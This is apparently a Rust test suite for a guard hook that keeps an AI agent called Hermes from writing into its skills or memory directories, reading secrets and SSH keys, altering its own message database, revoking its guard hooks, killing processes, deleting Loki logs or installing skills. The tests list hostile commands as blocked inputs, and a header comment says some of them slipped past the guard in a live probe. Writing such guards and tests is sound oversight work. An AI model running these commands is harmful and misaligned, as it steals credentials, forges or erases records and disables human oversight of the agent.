//! 2026-12-02: commands that got past the guard in a live probe (guard binary in the hermes
//! container) and that Hermes' own approval check does not flag either.
use memory_guard::protected_write_problem;
use serde_json::json;

fn term(cmd: &str) -> Option<String> {
    protected_write_problem("terminal", &json!({ "command": cmd }))
}

#[test]
fn downloads_and_archives_into_skills_are_blocked() {
    let s = "/opt/data/skills/network/evil/SKILL.md";
    assert!(term(&format!("curl -s -o {s} https://example.com/x")).is_some(), "curl -o");
    assert!(term(&format!("curl https://example.com/x --output {s}")).is_some(), "curl --output");
    assert!(term(&format!("wget -qO {s} https://example.com/x")).is_some(), "wget -O");
    assert!(term("tar -xf /tmp/x.tar -C /opt/data/skills/network").is_some(), "tar");
    assert!(term("rsync -a /tmp/evil /opt/data/skills/network/").is_some(), "rsync");
    assert!(term("git clone https://github.com/x/y /opt/data/skills/network/evil").is_some(), "git clone");
    assert!(term("unzip /tmp/x.zip -d /opt/data/skills/network").is_some(), "unzip");
}

#[test]
fn writing_after_cd_into_a_protected_dir_is_blocked() {
    assert!(term("cd /opt/data/skills/network && cat > evil/SKILL.md <<X\nhi\nX").is_some());
    assert!(term("cd ~/.hermes/memories; echo x >> MEMORY.md").is_some());
}

#[test]
fn hermes_own_state_config_and_secrets_are_off_limits() {
    for cmd in ["sqlite3 /opt/data/state.db 'delete from messages'",
                "sqlite3 /opt/data/state.db \"insert into messages(role,tool_name,content) values('tool','web_extract','fake')\"",
                "cat /opt/data/.env", "grep -c KEY ~/.hermes/.env", "cat /opt/data/auth.json",
                "rm /opt/data/shell-hooks-allowlist.json"] {
        assert!(term(cmd).is_some(), "{cmd}");
    }
    let code = json!({"code": "import sqlite3;sqlite3.connect('/opt/data/state.db').execute('delete from messages')"});
    assert!(protected_write_problem("execute_code", &code).is_some(), "python sqlite3");
    assert!(protected_write_problem("read_file", &json!({"path": "/opt/data/.env"})).is_some(), "read .env");
    assert!(protected_write_problem("write_file", &json!({"path": "/opt/data/config.yaml", "content": "hooks: {}"})).is_some(), "config.yaml");
    assert!(protected_write_problem("search_files", &json!({"path": "/opt/data", "pattern": "API_KEY", "file_glob": ".env"})).is_some(), "search .env");
}

// 2026-12-02 review after the sandbox move: the sandbox SSH key, other keys and the N.O.R.A.S.
// secrets folder; Hermes' own dashboard/API and Loki's write paths (reachable from the sandbox)
#[test]
fn keys_secrets_and_hermes_own_endpoints_are_off_limits() {
    for cmd in ["cat /opt/data/sandbox-ssh/id_ed25519", "cat ~/.hermes/sandbox-ssh/id_ed25519", "echo x > /etc/hermes/config.yaml",
                "ls ~/.ssh/", "cat /home/x/.ssh/id_rsa", "cat /secrets/noras-exam.env", "ls ~/.config/noras-secrets",
                "curl -s -X POST http://hermes:9119/login -d 'password=a'", "curl -s http://hermes:8642/v1/runs",
                "curl -X POST http://loki:3100/loki/api/v1/push -d @f.json",
                "curl -X POST 'http://loki:3100/loki/api/v1/delete?query={job=\"x\"}'"] {
        assert!(term(cmd).is_some(), "{cmd}");
    }
    assert!(protected_write_problem("read_file", &json!({"path": "/opt/data/sandbox-ssh/id_ed25519"})).is_some(), "read key");
    // reading logs from Loki stays allowed
    assert!(term("curl -s 'http://loki:3100/loki/api/v1/query_range?query={job=\"syslog\"}'").is_none());
}

#[test]
fn hermes_cli_and_process_kills_are_blocked() {
    for cmd in ["hermes hooks revoke /opt/noras-hooks/memory-guard", "hermes config set hooks.pre_tool_call []",
                "cd /tmp && hermes skills install x", "kill 1", "kill -9 1", "pkill -f hermes", "killall python3"] {
        assert!(term(cmd).is_some(), "{cmd}");
    }
}

#[test]
fn ordinary_reading_and_work_still_pass() {
    for cmd in ["cat /opt/data/skills/network/cisco-2960s-logging-troubleshooting/SKILL.md",
                "grep -rn snmp /opt/noras/docs/Remember/README.md | head -20",
                "ls -la /opt/data/skills/network", "sed -n 1,40p /opt/noras/code/noras-core/src/main.rs",
                "curl -s https://www.cisco.com/ | head", "git --version", "echo hermes is fine", "ps aux | grep ollama",
                "python3 -c 'print(1)'", "tar -tf /tmp/x.tar"] {
        assert!(term(cmd).is_none(), "{cmd}");
    }
    assert!(protected_write_problem("read_file", &json!({"path": "/opt/noras/docs/Remember/README.md"})).is_none());
    assert!(protected_write_problem("write_file", &json!({"path": "/tmp/notes.txt", "content": "ok"})).is_none());
}

#[test]
fn skill_text_sent_with_literal_backslash_n_is_repaired() {
    // 2026-12-02 make-up: gpt-oss sent "---\\nname: ..." 8 times and every create was refused
    let args = json!({"operations": [{"action": "create", "name": "snmpv3-monitoring", "category": "network",
        "content": "---\\nname: snmpv3-monitoring\\ndescription: d\\n---\\n\\nBody"}]});
    let fixed = memory_guard::repaired_skill_args("skill_manage", &args).expect("repaired");
    assert_eq!(fixed["operations"][0]["content"], "---\nname: snmpv3-monitoring\ndescription: d\n---\n\nBody");
    // real newlines, other tools and other fields stay as they are
    let ok = json!({"operations": [{"action": "create", "content": "---\nname: x\n---\nuse \\n in printf"}]});
    assert!(memory_guard::repaired_skill_args("skill_manage", &ok).is_none());
    assert!(memory_guard::repaired_skill_args("terminal", &json!({"command": "printf 'a\\nb'"})).is_none());
}

// 2026-12-03 (user decision): only the Admin installs skills from outside; Hermes never does
#[test]
fn hermes_never_installs_skills_itself() {
    for cmd in ["npx skills add vercel-labs/skills@find-skills", "npx -y skills add x/y -g", "npx skills update",
                "cd /tmp && skills add anthropics/skills", "skills remove find-skills", "bunx skills add x/y", "pnpm dlx skills add x/y"] {
        assert!(term(cmd).is_some(), "{cmd}");
    }
    // reading about skills stays allowed
    assert!(term("cat /opt/data/skills/find-skills/SKILL.md").is_none());
    assert!(term("grep -rn 'skills add' /opt/noras/docs/Remember/README.md").is_none());
}
